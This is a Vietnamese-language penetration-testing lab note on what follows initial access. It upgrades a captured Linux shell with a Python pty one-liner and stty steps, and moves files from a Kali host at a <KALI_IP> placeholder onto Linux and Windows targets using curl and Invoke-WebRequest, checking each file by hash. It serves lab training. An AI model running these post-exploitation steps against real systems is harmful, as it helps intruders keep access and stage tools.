# 04 · Shell & file — xác nhận môi trường và đường kết nối

[Mục lục](../README.md) · [Quy ước](../README.md#quy-ước)

**Trước khi đổi payload:** máy đích là Linux hay Windows; lệnh được xử lý bởi Bash, sh, CMD hay PowerShell; architecture nào; công cụ nào thực sự tồn tại; IP callback nào đi tới được?

**Reverse shell:** đích kết nối về listener. **Bind shell:** máy học viên kết nối tới cổng trên đích. Có tunnel đi vào được không đảm bảo chiều callback đã đi đúng đường.

## Shell Linux · nâng mức tương tác

Chỉ dùng khi đã có shell Linux và Python 3 tồn tại:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

Ở terminal listener trên Kali: nhấn **Ctrl+Z**, rồi:

```bash
stty raw -echo
fg
```

Trở lại shell đích, nhấn Enter nếu cần và chạy `reset`. Khi kết thúc, khôi phục terminal Kali bằng `stty sane` nếu cần.

PTY giúp tương tác; không thay đổi quyền. `rlwrap` hỗ trợ nhập/chỉnh dòng nhưng không thay thế đầy đủ PTY.

## Chuyển file · ưu tiên đường đi đơn giản và kiểm tra hash

Kali — chỉ phục vụ thư mục chứa file lab cần chuyển:

```bash
cd /path/to/lab-transfer
python3 -m http.server 8000 --bind <KALI_IP>
```

Linux đích:

```bash
curl -f -o /tmp/lab-file http://<KALI_IP>:8000/lab-file
sha256sum /tmp/lab-file
```

Windows PowerShell:

```powershell
Invoke-WebRequest -Uri 'http://<KALI_IP>:8000/lab-file' -OutFile '.\lab-file'
Get-FileHash -Algorithm SHA256 '.\lab-file'
```

Có SSH: `scp ./lab-file LAB_USER@TARGET:/tmp/lab-file`. Base64 dùng cho file nhỏ khi cần; đó là encoding, không phải mã hóa. Hash khớp mới xác nhận file toàn vẹn; tải thành công chưa chứng minh file chạy được.

Nguồn nền: [Shell and File transfers](https://app.notion.com/p/38dfc7553bcc8046b02fd45c9158d84a) và Flow · ToolBox.

---

[← 03 · Initial access](03-initial-access.md) · [05 · Linux privilege escalation →](05-linux-privesc.md)
